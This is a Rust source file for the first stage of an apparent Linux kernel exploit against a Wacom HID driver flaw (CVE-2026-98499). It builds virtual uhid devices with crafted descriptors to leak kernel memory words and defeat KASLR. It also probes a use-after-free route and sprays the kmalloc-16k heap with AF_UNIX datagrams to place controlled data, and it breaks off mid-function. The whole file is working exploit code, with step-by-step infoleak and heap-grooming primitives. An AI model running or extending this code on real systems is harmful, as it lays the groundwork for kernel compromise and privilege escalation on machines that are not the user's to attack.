//! Stage 1: CVE-2026-98499 serial-enforce OOB read as a KASLR word oracle.
//!
//! This only creates a virtual Wacom anchor device and reads one 32-bit word
//! from the uhid object through the driver's serial-enforcement loop. It does
//! not free or corrupt anything.

use crate::evdev;
use crate::hid;
use crate::uhid::{self, Event};
use std::fs::File;
use std::io;
use std::thread::sleep;
use std::time::{Duration, Instant};

pub const WACOM_VID: u32 = 0x056a;
pub const ANCHOR_NAME: &str = "wacom-anchor";

pub struct Anchor {
    pub fd: File,
    pub evfd: File,
    pub node: String,
    pub name: Option<String>,
    pub driver: Option<String>,
}

impl Anchor {
    pub fn close(mut self) {
        let _ = uhid::send(&mut self.fd, &Event::destroy());
    }
}

pub(crate) fn pump_until_start(fd: &mut File, timeout: Duration) -> io::Result<()> {
    let deadline = Instant::now() + timeout;
    loop {
        if let Some(ev) = uhid::try_read(fd)? {
            match ev.kind() {
                uhid::UHID_START => return Ok(()),
                uhid::UHID_GET_REPORT => {
                    let _ = uhid::send(fd, &Event::get_report_reply(ev.id()));
                }
                uhid::UHID_SET_REPORT => {
                    let _ = uhid::send(fd, &Event::set_report_reply(ev.id()));
                }
                _ => {}
            }
        }
        if Instant::now() >= deadline {
            return Err(io::Error::new(
                io::ErrorKind::TimedOut,
                "uhid probe did not reach UHID_START",
            ));
        }
        sleep(Duration::from_millis(5));
    }
}

pub fn probe(index: u16) -> io::Result<Anchor> {
    let before = evdev::list_events();
    let mut fd = uhid::open()?;

    let desc = hid::leak_descriptor(index);
    let create = Event::create2(
        ANCHOR_NAME,
        "",
        ANCHOR_NAME,
        &desc,
        uhid::BUS_USB,
        WACOM_VID,
        0x2200 + index as u32,
        0,
        0,
    );
    uhid::send(&mut fd, &create)?;

    let node = evdev::find_new_event(&before, Duration::from_millis(3000)).ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::NotFound,
            "no evdev node appeared for the anchor device",
        )
    })?;
    let evfd = evdev::open_event(&node)?;
    pump_until_start(&mut fd, Duration::from_millis(3000))?;
    let (name, driver) = evdev::identify(&node);
    Ok(Anchor {
        fd,
        evfd,
        node,
        name,
        driver,
    })
}

pub(crate) fn create_device(
    name: &str,
    phys: &str,
    uniq: &str,
    desc: &[u8],
    product: u32,
) -> io::Result<(File, String)> {
    let before = evdev::list_events();
    let mut fd = uhid::open()?;
    let ev = Event::create2(
        name,
        phys,
        uniq,
        desc,
        uhid::BUS_USB,
        WACOM_VID,
        product,
        0,
        0,
    );
    uhid::send(&mut fd, &ev)?;
    let node = evdev::find_new_event(&before, Duration::from_millis(3000)).ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::NotFound,
            format!("no evdev node appeared for {name}"),
        )
    })?;
    Ok((fd, node))
}

/// Pairing probe for the 99490 route. Creates a Bamboo Pad touch interface
/// and a Bamboo Pen sibling with the same physical path, then sends one
/// benign pad report. If the pad reroutes to `shared->pen`, the pen evdev
/// receives events. No device is removed and no UAF is triggered.
pub fn pair_test() -> io::Result<()> {
    let (mut pad_fd, pad_node) = create_device(
        "bamboo-pad",
        "uhidpair/99",
        "bamboo-pad",
        &hid::bamboo_pad_descriptor(),
        0x318,
    )?;
    let (mut pen_fd, pen_node) = create_device(
        "bamboo-pen",
        "uhidpair/99",
        "bamboo-pen",
        &hid::bamboo_pen_descriptor(),
        0xd4,
    )?;
    println!("pad_node={pad_node} pen_node={pen_node}");

    let mut pad_ev = evdev::open_event(&pad_node)?;
    let mut pen_ev = evdev::open_event(&pen_node)?;
    println!("pad evdev name={:?} id={:?}", evdev::name(&pad_ev), evdev::id(&pad_ev));
    println!("pen evdev name={:?} id={:?}", evdev::name(&pen_ev), evdev::id(&pen_ev));
    pump_until_start(&mut pad_fd, Duration::from_millis(3000))?;
    pump_until_start(&mut pen_fd, Duration::from_millis(3000))?;
    evdev::drain(&mut pad_ev);
    evdev::drain(&mut pen_ev);

    // Bamboo report ID 16, 32-byte packet; data[1] bit 0 requests the
    // pen reroute. The pen is still alive here.
    let mut payload = [0u8; 32];
    payload[0] = 16;
    payload[1] = 0x01;
    // The first byte after the pad report ID is the pen-event trigger; the
    // following bytes are rerouted as the pen report body (after its report
    // ID is replaced with 3). Set Tip Switch + In Range so the pen input
    // device has a state change to deliver.
    payload[2] = 0x03;
    payload[3] = 0x10;
    payload[4] = 0x10;
    uhid::send(&mut pad_fd, &Event::input2(&payload, payload.len()))?;

    let pen_events = evdev::read_any(&mut pen_ev, Duration::from_millis(800));
    let pad_events = evdev::read_any(&mut pad_ev, Duration::from_millis(100));
    println!("pen_events={pen_events:?}");
    println!("pad_events={pad_events:?}");

    let _ = uhid::send(&mut pad_fd, &Event::destroy());
    let _ = uhid::send(&mut pen_fd, &Event::destroy());
    Ok(())
}

/// Leak a 64-bit word (two 32-bit leaks) with retries. The two halves come
/// from separate anchors; for kernel text/heap pointers the upper 32 bits
/// are stable across allocations in the same boot.
pub fn leak_u64(index: u16) -> io::Result<u64> {
    let mut last = io::Error::new(io::ErrorKind::Other, "no leak attempt");
    for _ in 0..5 {
        match (leak_word(index), leak_word(index.wrapping_add(1))) {
            (Ok(lo), Ok(hi)) => return Ok(((hi as u64) << 32) | lo as u64),
            (a, b) => {
                if let Err(e) = a {
                    last = e;
                } else if let Err(e) = b {
                    last = e;
                }
            }
        }
        sleep(Duration::from_millis(150));
    }
    Err(last)
}

/// Leak the 32-bit word selected by `index` from the anchor's uhid object.
pub fn leak_word(index: u16) -> io::Result<u32> {
    let mut a = probe(index)?;
    evdev::drain(&mut a.evfd);
    // Report ID 1, InRange=1, four zero payload bytes. The Wacom driver
    // extracts the ToolSerial from an offset that the inflated usage array
    // pushes outside the received report and into the uhid object.
    let payload = [0x01u8, 0x01, 0x00, 0x00, 0x00, 0x00];
    uhid::send(&mut a.fd, &Event::input2(&payload, 6))?;
    let val = evdev::read_msc_serial(&mut a.evfd, Duration::from_millis(600));
    a.close();
    val.ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::TimedOut,
            "no MSC_SERIAL value was delivered",
        )
    })
}

/// Create one anchor whose HID descriptor exposes one report ID per index.
/// The uhid object base stays fixed, so words read through different report
/// IDs belong to the same address range and can be combined into 64-bit
/// values (unlike `leak_word`, which creates a new anchor per word).
pub fn probe_multi(indices: &[u16]) -> io::Result<Anchor> {
    let before = evdev::list_events();
    let mut fd = uhid::open()?;
    let desc = hid::leak_multi_descriptor(indices);
    let product = 0x2200u32 + indices[0] as u32;
    let create = Event::create2(
        "wacom-multi",
        "",
        "wacom-multi",
        &desc,
        uhid::BUS_USB,
        WACOM_VID,
        product,
        0,
        0,
    );
    uhid::send(&mut fd, &create)?;
    let node = evdev::find_new_event(&before, Duration::from_millis(3000)).ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::NotFound,
            "no evdev node appeared for the multi anchor",
        )
    })?;
    let evfd = evdev::open_event(&node)?;
    pump_until_start(&mut fd, Duration::from_millis(3000))?;
    let (name, driver) = evdev::identify(&node);
    Ok(Anchor {
        fd,
        evfd,
        node,
        name,
        driver,
    })
}

/// Send one InRange=1 report and read its leaked MSC_SERIAL value.
/// The caller must ensure the pen serial was reset (fresh anchor or
/// `multi_reset` after the previous read).
pub fn multi_read_word(a: &mut Anchor, report_id: u8, timeout: Duration) -> io::Result<u32> {
    let payload = [report_id, 0x01, 0x00, 0x00, 0x00, 0x00];
    uhid::send(&mut a.fd, &Event::input2(&payload, payload.len()))?;
    evdev::read_serial_or_zero(&mut a.evfd, timeout).ok_or_else(|| {
        io::Error::new(
            io::ErrorKind::TimedOut,
            format!("no event for report {report_id}"),
        )
    })
}

/// Send an InRange=0 report: wacom_wac_pen_event() clears serial[0],
/// tool[0] and id[0] at the end of the out-of-range transition, which
/// re-arms the serial-enforce path for the next report.
pub fn multi_reset(a: &mut Anchor) {
    let payload = [1u8, 0x00, 0x00, 0x00, 0x00, 0x00];
    let _ = uhid::send(&mut a.fd, &Event::input2(&payload, payload.len()));
    // Full drain window: the out-of-range report is processed by the uhid
    // worker and clears serial[0] at the end of its pen event. Do not stop
    // at the first SYN: a trailing SYN from the previous read may still be
    // queued, and returning early leaves serial[0] set for the next report.
    let _ = evdev::read_any(&mut a.evfd, Duration::from_millis(25));
}

pub fn read_window_u32(index: u16) -> io::Result<u32> {
    let hb = heartbeat_index(&[index]);
    let mut a = probe_multi(&[index, hb])?;
    let hb_id = if hb == index { 1 } else { 2 };
    let v = multi_read_word_checked(&mut a, 1, hb_id, Duration::from_millis(100));
    a.close();
    v
}

pub fn read_window_u64(index: u16) -> io::Result<u64> {
    let hi_index = index.wrapping_add(1);
    let hb = heartbeat_index(&[index, hi_index]);
    let mut last = io::Error::new(io::ErrorKind::Other, "no read attempt");
    for _ in 0..3 {
        match probe_multi(&[index, hi_index, hb]) {
            Ok(mut a) => {
                let hb_id = if hb == index { 1 } else if hb == hi_index { 2 } else { 3 };
                let lo = multi_read_word_checked(&mut a, 1, hb_id, Duration::from_millis(100));
                let hi = multi_read_word_checked(&mut a, 2, hb_id, Duration::from_millis(100));
                a.close();
                match (lo, hi) {
                    (Ok(lo), Ok(hi)) => return Ok(((hi as u64) << 32) | lo as u64),
                    (Err(e), _) | (_, Err(e)) => last = e,
                }
            }
            Err(e) => last = e,
        }
        sleep(Duration::from_millis(120));
    }
    Err(last)
}

/// Read the anchor's own `uhid_device.worker` wait-queue self pointer
/// (index 1096/1097) from a single anchor and derive the object base.
/// uhid->waitq.head.next == uhid + 0x1178 for an empty queue.
pub fn anchor_base() -> io::Result<(u64, u64)> {
    let mut last = io::Error::new(io::ErrorKind::Other, "no read attempt");
    for _ in 0..3 {
        match probe_multi(&[1096, 1097]) {
            Ok(mut a) => {
                let lo = multi_read_word(&mut a, 1, Duration::from_millis(100));
                multi_reset(&mut a);
                let hi = multi_read_word(&mut a, 2, Duration::from_millis(100));
                a.close();
                match (lo, hi) {
                    (Ok(lo), Ok(hi)) => {
                        let ptr = ((hi as u64) << 32) | lo as u64;
                        return Ok((ptr.wrapping_sub(0x1178), ptr));
                    }
                    (Err(e), _) | (_, Err(e)) => last = e,
                }
            }
            Err(e) => last = e,
        }
        sleep(Duration::from_millis(120));
    }
    Err(last)
}

/// Read up to 64 consecutive window words from one anchor.
pub fn scan_window(start: u16, count: u16) -> io::Result<Vec<(u16, u32)>> {
    let n = count.min(63).max(1);
    let mut indices = Vec::with_capacity(n as usize);
    for k in 0..n {
        indices.push(start.wrapping_add(k));
    }
    let hb = heartbeat_index(&indices);
    let hb_pos = match indices.iter().position(|&x| x == hb) {
        Some(p) => p,
        None => {
            indices.push(hb);
            indices.len() - 1
        }
    };
    let hb_id = (hb_pos + 1) as u8;
    let mut a = probe_multi(&indices)?;
    let mut out = Vec::with_capacity(n as usize);
    let mut err = None;
    for k in 0..n {
        match multi_read_word_checked(&mut a, (k + 1) as u8, hb_id, Duration::from_millis(100)) {
            Ok(v) => out.push((indices[k as usize], v)),
            Err(e) => {
                err = Some(e);
                break;
            }
        }
    }
    a.close();
    match err {
        Some(e) if out.is_empty() => Err(e),
        _ => Ok(out),
    }
}

/// Pick a known non-zero word index to use as a liveness heartbeat,
/// avoiding indices that are already part of the descriptor.
pub fn heartbeat_index(indices: &[u16]) -> u16 {
    for cand in [2288u16, 2289u16, 2284u16, 2286u16] {
        if !indices.contains(&cand) {
            return cand;
        }
    }
    2288
}

/// Read `target_id`; if no event arrives, read the heartbeat report on the
/// same anchor. A successful heartbeat proves the anchor still processes
/// reports, so a silent target read means the leaked word was zero.
pub fn multi_read_word_checked(
    a: &mut Anchor,
    target_id: u8,
    heartbeat_id: u8,
    timeout: Duration,
) -> io::Result<u32> {
    match multi_read_word(a, target_id, timeout) {
        Ok(v) => {
            multi_reset(a);
            Ok(v)
        }
        Err(first) => {
            multi_reset(a);
            match multi_read_word(a, heartbeat_id, timeout) {
                Ok(_) => {
                    multi_reset(a);
                    // One retry: a genuinely zero word stays silent twice.
                    match multi_read_word(a, target_id, timeout) {
                        Ok(v) => {
                            multi_reset(a);
                            Ok(v)
                        }
                        Err(_) => {
                            multi_reset(a);
                            Ok(0)
                        }
                    }
                }
                Err(_) => Err(first),
            }
        }
    }
}

/// Probe one report and return every evdev event seen, for diagnostics.
pub fn debug_events(index: u16, timeout: Duration) -> io::Result<Vec<(u16, u16, i32)>> {
    let mut a = probe_multi(&[index])?;
    let payload = [1u8, 0x01, 0x00, 0x00, 0x00, 0x00];
    uhid::send(&mut a.fd, &Event::input2(&payload, payload.len()))?;
    let evs = evdev::read_any(&mut a.evfd, timeout);
    a.close();
    Ok(evs)
}

/// Read up to 60 window words plus the anchor's own wait-queue base from a
/// single anchor, so every returned word has a known absolute address.
/// Returns (uhid_base, [(index, word)]).
pub fn dump_window(start: u16, count: u16) -> io::Result<(u64, Vec<(u16, u32)>)> {
    let n = count.min(60).max(1);
    let mut indices: Vec<u16> = Vec::new();
    for k in 0..n {
        indices.push(start.wrapping_add(k));
    }
    for extra in [1096u16, 1097u16] {
        if !indices.contains(&extra) {
            indices.push(extra);
        }
    }
    let hb = heartbeat_index(&indices);
    if !indices.contains(&hb) {
        indices.push(hb);
    }
    if indices.len() > 64 {
        return Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            "descriptor would exceed 64 report ids",
        ));
    }
    let id_of = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing report id"))
    };
    let base_lo_id = id_of(1096)?;
    let base_hi_id = id_of(1097)?;
    let hb_id = id_of(hb)?;
    let mut a = probe_multi(&indices)?;
    let lo = multi_read_word_checked(&mut a, base_lo_id, hb_id, Duration::from_millis(100));
    let hi = multi_read_word_checked(&mut a, base_hi_id, hb_id, Duration::from_millis(100));
    let ptr = match (lo, hi) {
        (Ok(lo), Ok(hi)) => ((hi as u64) << 32) | lo as u64,
        (Err(e), _) | (_, Err(e)) => {
            a.close();
            return Err(e);
        }
    };
    let u = ptr.wrapping_sub(0x1178);
    let mut out = Vec::with_capacity(n as usize);
    let mut err = None;
    for k in 0..n {
        let id = id_of(indices[k as usize])?;
        match multi_read_word_checked(&mut a, id, hb_id, Duration::from_millis(100)) {
            Ok(v) => out.push((indices[k as usize], v)),
            Err(e) => {
                err = Some(e);
                break;
            }
        }
    }
    a.close();
    match err {
        Some(e) if out.is_empty() => Err(e),
        _ => Ok((u, out)),
    }
}
/// Create an anchor, then several neighbouring UHID devices, and inspect the
/// anchor's window at 16 KiB-aligned candidate bases for their self pointers
/// and `uhid->hid` field. Demonstrates whether the relative window can reach
/// other slab objects allocated after the anchor.
pub fn neighbor_scan(neighbors: usize) -> io::Result<()> {
    let slots = 2usize;
    let mut indices: Vec<u16> = vec![1096, 1097, 2288];
    let mut cand: Vec<(usize, u16, u16, u16, u16)> = Vec::new();
    let mut add_idx = |indices: &mut Vec<u16>, i: u16| {
        if !indices.contains(&i) {
            indices.push(i);
        }
    };
    for k in 1..=slots {
        let base = (k as u64) << 14;
        let mk = |off: u64| (((off - 0x58) / 4) as u16);
        let iw = mk(base + 0x1178);
        let is = mk(base + 0x2408);
        let ih = mk(base + 0x48);
        let ihh = ih.wrapping_add(1);
        for i in [iw, is, ih, ihh] {
            add_idx(&mut indices, i);
        }
        cand.push((k, iw, is, ih, ihh));
    }
    if indices.len() > 64 {
        return Err(io::Error::new(io::ErrorKind::InvalidInput, "too many probes"));
    }
    let id_of = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let mut a = probe_multi(&indices)?;
    let hb_id = id_of(2288)?;
    let lo = multi_read_word_checked(&mut a, id_of(1096)?, hb_id, Duration::from_millis(100));
    let hi = multi_read_word_checked(&mut a, id_of(1097)?, hb_id, Duration::from_millis(100));
    let u = match (lo, hi) {
        (Ok(lo), Ok(hi)) => (((hi as u64) << 32) | lo as u64).wrapping_sub(0x1178),
        (Err(e), _) | (_, Err(e)) => {
            a.close();
            return Err(e);
        }
    };
    println!("anchor uhid=0x{u:016x}");

    let mut neigh = Vec::new();
    for n in 0..neighbors {
        let mut fd = uhid::open()?;
        let desc = hid::leak_descriptor(2284);
        let ev = Event::create2(
            &format!("wacom-neigh-{n}"),
            "",
            &format!("wacom-neigh-{n}"),
            &desc,
            uhid::BUS_USB,
            WACOM_VID,
            0x2acc,
            0,
            0,
        );
        if uhid::send(&mut fd, &ev).is_err() {
            continue;
        }
        if pump_until_start(&mut fd, Duration::from_millis(2000)).is_err() {
            let _ = uhid::send(&mut fd, &Event::destroy());
            continue;
        }
        neigh.push(fd);
    }
    println!("created {} neighbours", neigh.len());

    let mut hits = 0;
    for &(k, iw, is, ih, ihh) in &cand {
        let base = u.wrapping_add((k as u64) << 14);
        let waitq_addr = base.wrapping_add(0x1178);
        let self_addr = base.wrapping_add(0x2408);
        let vw = multi_read_word_checked(&mut a, id_of(iw)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let vs = multi_read_word_checked(&mut a, id_of(is)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let vh = multi_read_word_checked(&mut a, id_of(ih)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let vhh = multi_read_word_checked(&mut a, id_of(ihh)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let w_ok = vw as u64 == (waitq_addr & 0xffffffff);
        let s_ok = vs as u64 == (self_addr & 0xffffffff);
        let h_ok = (vhh >> 16) == 0xffff;
        if w_ok || s_ok || h_ok {
            hits += 1;
            println!(
                "k={k} base=0x{base:016x} waitq=0x{vw:08x} self=0x{vs:08x} hid=0x{vhh:08x}{vh:08x} waitq_self={w_ok} self_self={s_ok} hid_ptr={h_ok}"
            );
        }
    }
    println!("neighbour candidates matched: {hits}/{slots}");
    for mut fd in neigh {
        let _ = uhid::send(&mut fd, &Event::destroy());
    }
    a.close();
    Ok(())
}
/// Ground-truth check for the window read: trace the real kmalloc pointers
/// of the anchor uhid_device (req 9248) and neighbouring hid_devices
/// (req 7856), then compare with addresses derived from the window read.
pub fn verify_ground_truth() -> io::Result<()> {
    let mut indices: Vec<u16> = vec![1096, 1097, 2288];
    let mut add = |i: u16| {
        if !indices.contains(&i) {
            indices.push(i);
        }
    };
    // Window slots U+0x4000 and U+0x8000: waitq self pointer and hid pointer.
    let iw1 = (0x4000u64 + 0x1178 - 0x58) as u16 / 4; // 0x1448
    let ih1 = (0x4000u64 + 0x48 - 0x58) as u16 / 4;   // 0x0ffc
    let iw2 = (0x8000u64 + 0x1178 - 0x58) as u16 / 4; // 0x2448
    let ih2 = (0x8000u64 + 0x48 - 0x58) as u16 / 4;   // 0x1ffc
    let mut fixed = vec![iw1, iw1.wrapping_add(1), ih1, ih1.wrapping_add(1),
                         iw2, iw2.wrapping_add(1), ih2, ih2.wrapping_add(1)];
    for i in fixed.drain(..) {
        add(i);
    }
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;

    crate::trace::enable_kmem()?;
    crate::trace::reset();
    crate::trace::kick();
    crate::trace::start()?;
    let mut a = probe_multi(&indices)?;
    let mut neigh = Vec::new();
    for n in 0..6 {
        let mut fd = uhid::open()?;
        let ev = Event::create2(
            &format!("wacom-verify-{n}"),
            "",
            &format!("wacom-verify-{n}"),
            &hid::leak_descriptor(2284),
            uhid::BUS_USB,
            WACOM_VID,
            0x2acc,
            0,
            0,
        );
        if uhid::send(&mut fd, &ev).is_ok()
            && pump_until_start(&mut fd, Duration::from_millis(2000)).is_ok()
        {
            neigh.push(fd);
        }
    }
    let _ = crate::trace::stop();
    let _ = crate::trace::disable_kmem();

    let pid = std::process::id();
    let allocs = crate::trace::read_allocs();

    let lo = multi_read_word_checked(&mut a, rid(1096)?, hb_id, Duration::from_millis(100))?;
    let hi = multi_read_word_checked(&mut a, rid(1097)?, hb_id, Duration::from_millis(100))?;
    let u = (((hi as u64) << 32) | lo as u64).wrapping_sub(0x1178);
    println!("pid={pid} neighbours={}", neigh.len());
    println!("read U=0x{u:016x}");
    let u_hit = allocs.iter().any(|x| x.pid == pid && x.req == 9248 && x.ptr == u);
    println!("U_matches_traced_9248={u_hit}");
    let mut u9248 = Vec::new();
    let mut h7856 = Vec::new();
    for x in allocs.iter().filter(|x| x.pid == pid) {
        if x.req == 9248 {
            u9248.push(x.ptr);
        }
        if x.req == 7856 {
            h7856.push(x.ptr);
        }
    }
    println!("traced 9248: {:x?}", u9248);
    println!("traced 7856: {:x?}", h7856);

    for (k, iw, ih, ihh) in [(1usize, iw1, ih1, ih1.wrapping_add(1)),
                             (2usize, iw2, ih2, ih2.wrapping_add(1))] {
        let base = u.wrapping_add((k as u64) << 14);
        let waitq_addr = base.wrapping_add(0x1178);
        let vw = multi_read_word_checked(&mut a, rid(iw)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let vlo = multi_read_word_checked(&mut a, rid(ih)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let vhi = multi_read_word_checked(&mut a, rid(ihh)?, hb_id, Duration::from_millis(100))
            .unwrap_or(0);
        let nhid = ((vhi as u64) << 32) | vlo as u64;
        let slot_ok = vw as u64 == (waitq_addr & 0xffffffff);
        let traced_slot = u9248.contains(&base);
        let hid_ok = h7856.contains(&nhid);
        println!(
            "k={k} base=0x{base:016x} waitq=0x{vw:08x} slot_self={slot_ok} traced_slot={traced_slot} nhid=0x{nhid:016x} hid_traced={hid_ok}"
        );
    }
    for mut fd in neigh {
        let _ = uhid::send(&mut fd, &Event::destroy());
    }
    a.close();
    Ok(())
}
/// Create N anchors at once, read every base, find the closest pair whose
/// uhid objects are no farther than the window limit (0xC000), then read
/// whatever fields of the higher object fit into the lower object's window.
pub fn multi_pair_scan(n: usize) -> io::Result<()> {
    let indices: Vec<u16> = vec![1096, 1097, 2288, 0x1448, 0x18ec, 0x0ffc, 0x0ffd, 0x1000];
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    let read_base = |a: &mut Anchor| -> io::Result<u64> {
        let ll = multi_read_word_checked(a, rid(1096)?, hb_id, Duration::from_millis(100))?;
        let hh = multi_read_word_checked(a, rid(1097)?, hb_id, Duration::from_millis(100))?;
        Ok((((hh as u64) << 32) | ll as u64).wrapping_sub(0x1178))
    };
    let mut anchors: Vec<Anchor> = Vec::new();
    for _ in 0..n.max(2) {
        match probe_multi(&indices) {
            Ok(a) => anchors.push(a),
            Err(_) => break,
        }
    }
    let mut bases = Vec::new();
    for a in anchors.iter_mut() {
        match read_base(a) {
            Ok(u) => bases.push(u),
            Err(_) => bases.push(0),
        }
    }
    for (i, u) in bases.iter().enumerate() {
        println!("anchor[{i}] u=0x{u:016x}");
    }
    let mut best: Option<(usize, usize, u64)> = None;
    let mut min_delta = u64::MAX;
    for i in 0..bases.len() {
        for j in 0..bases.len() {
            if i == j || bases[i] == 0 || bases[j] == 0 || bases[j] <= bases[i] {
                continue;
            }
            let d = bases[j] - bases[i];
            if d < min_delta {
                min_delta = d;
            }
            if d <= 0xC000 && best.map(|(_, _, bd)| d < bd).unwrap_or(true) {
                best = Some((i, j, d));
            }
        }
    }
    let (li, hi, d) = match best {
        Some(v) => v,
        None => {
            for mut a in anchors {
                a.close();
            }
            return Err(io::Error::new(
                io::ErrorKind::NotFound,
                format!("no pair within 0xc000; min delta=0x{min_delta:x}"),
            ));
        }
    };
    let low_u = bases[li];
    let high_u = bases[hi];
    println!("pair low[{li}]=0x{low_u:016x} high[{hi}]=0x{high_u:016x} delta=0x{d:x}");

    // Marker goes to the higher device's input buffer at object+0x56.
    if d + 0x58 <= 0xC054 {
        let payload = [1u8, 0x01, 0x11, 0x22, 0x33, 0x44];
        let _ = uhid::send(&mut anchors[hi].fd, &Event::input2(&payload, payload.len()));
        sleep(Duration::from_millis(20));
    }
    let idx_of = |off: u64| -> Option<u16> {
        if off < 0x5C || (off - 0x58) % 4 != 0 {
            return None;
        }
        let i = (off - 0x58) / 4;
        if i > 12287 {
            return None;
        }
        Some(i as u16)
    };
    let rd = |low: &mut Anchor, off: u64| -> u32 {
        match idx_of(off) {
            Some(i) => match rid(i) {
                Ok(id) => multi_read_word_checked(low, id, hb_id, Duration::from_millis(100)).unwrap_or(0),
                Err(_) => 0,
            },
            None => 0,
        }
    };
    let (hlo, hhi, waitq, selfp, marker) = {
        let low = &mut anchors[li];
        let hlo = rd(low, d + 0x48);
        let hhi = rd(low, d + 0x4c);
        let waitq = rd(low, d + 0x1178);
        let selfp = rd(low, d + 0x2408);
        let marker = rd(low, d + 0x58);
        (hlo, hhi, waitq, selfp, marker)
    };
    let nhid = ((hhi as u64) << 32) | hlo as u64;
    let heap_hid = (hhi >> 24) == 0xff && (((hhi >> 16) & 0xff) & 0xf0) == 0x80;
    let waitq_ok = idx_of(d + 0x1178).is_some() && waitq as u64 == ((high_u + 0x1178) & 0xffffffff);
    let self_ok = idx_of(d + 0x2408).is_some() && selfp as u64 == ((high_u + 0x2408) & 0xffffffff);
    let marker_ok = marker == 0x44332211;
    println!(
        "window: hid=0x{nhid:016x}(heap={heap_hid}) waitq=0x{waitq:08x}({waitq_ok}) self=0x{selfp:08x}({self_ok}) marker=0x{marker:08x}({marker_ok})"
    );
    for mut a in anchors {
        a.close();
    }
    Ok(())
}

/// Create an anchor, spray controllable kmalloc-16k skb data (AF_UNIX
/// datagrams), and scan the window's 16 KiB-aligned slots for the marker
/// word at payload offset 0x40 (NET_SKB_PAD). Demonstrates placing and
/// reading a controlled object inside the relative read window.
pub fn spray_window() -> io::Result<()> {
    use std::os::unix::net::UnixDatagram;
    const MARK: u32 = 0xdead_beef;
    let mut indices: Vec<u16> = vec![1096, 1097, 2288];
    let mut cands: Vec<(usize, u16, u64)> = Vec::new(); // (slot k, index, slot offset)
    for k in 1..=3usize {
        for o in [0x40u64, 0x44, 0x48, 0x4c, 0x50, 0x54] {
            let off = ((k as u64) << 14) + o;
            let i = ((off - 0x58) / 4) as u16;
            if !indices.contains(&i) {
                indices.push(i);
            }
            cands.push((k, i, off));
        }
    }
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    let mut a = probe_multi(&indices)?;
    let lo = multi_read_word_checked(&mut a, rid(1096)?, hb_id, Duration::from_millis(100))?;
    let hi = multi_read_word_checked(&mut a, rid(1097)?, hb_id, Duration::from_millis(100))?;
    let u = (((hi as u64) << 32) | lo as u64).wrapping_sub(0x1178);
    println!("anchor u=0x{u:016x}");

    let (tx, rx) = UnixDatagram::pair()?;
    let _ = tx.set_nonblocking(true);
    let mut payload = vec![0x41u8; 15000];
    payload[0..4].copy_from_slice(&MARK.to_le_bytes());
    let mut sent = 0;
    for _ in 0..96 {
        match tx.send(&payload) {
            Ok(_) => sent += 1,
            Err(_) => break,
        }
    }
    println!("sprayed datagrams={sent} recv_q_kept_alive");

    let mut hits = 0;
    for (k, i, off) in cands {
        if let Ok(id) = rid(i) {
            let v = multi_read_word_checked(&mut a, id, hb_id, Duration::from_millis(100))
                .unwrap_or(0);
            if v == MARK {
                hits += 1;
                println!(
                    "MARKER HIT slot k={k} off=0x{off:x} addr=0x{:016x}",
                    u.wrapping_add(off)
                );
            }
        }
    }
    println!("marker hits={hits}");
    drop(rx);
    drop(tx);
    a.close();
    Ok(())
}

/// Spray kmalloc-16k skb data from every CPU (multiple AF_UNIX socketpairs
/// per CPU), while scanning the anchor window's 16 KiB slots for a marker
/// placed at payload offset 0x40 (NET_SKB_PAD).
pub fn spray_all() -> io::Result<()> {
    use std::os::unix::net::UnixDatagram;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Arc;
    use std::thread;
    const MARK: u32 = 0xdead_beef;
    static STOP: AtomicBool = AtomicBool::new(false);

    let mut indices: Vec<u16> = vec![1096, 1097, 2288];
    let mut cands: Vec<(usize, u16, u64)> = Vec::new();
    for k in 1..=3usize {
        for o in [0x40u64, 0x44, 0x48, 0x4c, 0x50, 0x54] {
            let off = ((k as u64) << 14) + o;
            let i = ((off - 0x58) / 4) as u16;
            if !indices.contains(&i) {
                indices.push(i);
            }
            cands.push((k, i, off));
        }
    }
    let rid = |want: u16| -> io::Result<u8> {
        indices
            .iter()
            .position(|&x| x == want)
            .map(|p| (p + 1) as u8)
            .ok_or_else(|| io::Error::new(io::ErrorKind::Other, "missing id"))
    };
    let hb_id = rid(2288)?;
    let mut a = probe_multi(&indices)?;
    let lo = multi_read_word_checked(&mut a, rid(1096)?, hb_id, Duration::from_millis(100))?;
    let hi = multi_read_word_checked(&mut a, rid(1097)?, hb_id, Duration::from_millis(100))?;
    let u = (((hi as u64) << 32) | lo as u64).wrapping_sub(0x1178);
    println!("anchor u=0x{u:016x}");

    extern "C" {
        fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u64) -> i32;
    }
    let stop = Arc::new(AtomicBool::new(false));
    let mut handles = Vec::new();
    for cpu in 0..8usize {
        let stop = stop.clone();
        handles.push(thread::spawn(move || {
            let mask: u64 = 1u64 << (cpu & 63);
            unsafe { sched_setaffinity(0, 8, &mask) };
            let mut payload = vec![0x41u8; 9000];
            payload[0..4].copy_from_slice(&MARK.to_le_bytes());
